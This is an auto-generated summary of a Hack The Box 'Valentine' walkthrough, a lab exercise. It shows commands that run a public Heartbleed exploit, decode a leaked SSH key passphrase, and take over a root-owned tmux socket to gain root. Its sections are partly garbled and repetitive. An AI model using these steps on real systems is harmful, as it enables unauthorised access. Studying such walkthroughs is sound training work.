# Write Up Valentine

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-425B1C2EAFD81CC4`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Valentine/IceL0rd-Valentine.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Valentine/IceL0rd-Valentine.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

After we see that port: 80 and 443 are open I went to check the webpage. Both are the same page Port 80 web page. Port 433 web page. After reviewing the web page, I couldn ’ t find any useful information. Next thing that I did was trying to find files/directories on the webpage.

## Concept

After we see that port: 80 and 443 are open I went to check the webpage. Both are the same page Port 80 web page. Port 433 web page. After reviewing the web page, I couldn ’ t find any useful information. Next thing that I did was trying to find files/directories on the webpage.

## Objective

Reproduce the documented solution for Write Up Valentine and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Post-Exploitation

## Tools

nmap, gobuster, wget, python, file, john, cyberchef

## Phases

### exploitation: Exploitation

Searchsploit heartbleed Now we need to copy this file to our system. searchsploit -m multiple/remote/32764.py python 32764.py {target_ip} | more We see a bse64 encoded text. aGVhcnRibGVlZGJlbGlldmV0aGVoeXBlCg== We need to decode it. echo "aGVhcnRibGVlZGJlbGlldmV0aGVoeXBlCg==" |base64 -d; echo heartbleedbelievethehype heartbleedbelievethehype Now that we have a password we can enter the password of the encrypted SSH key. sudo ssh -i enc-ssh-key.pub hype@{target_ip} whoami && ifconfig && cat user.

**Expected:** We see a bse64 encoded text.

### exploitation: Post-Exploitation

By looking into bash_history, we see that something interesting. When we look into that file, we see it ’ s owned by root. Now we can attach this tmux session and we are root. tmux -S /.devs/dev_sess whoami && ifconfig && cat /root/root.txt; echo

**Expected:** we see that something interesting.

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Valentine/IceL0rd-Valentine.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Valentine/IceL0rd-Valentine.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
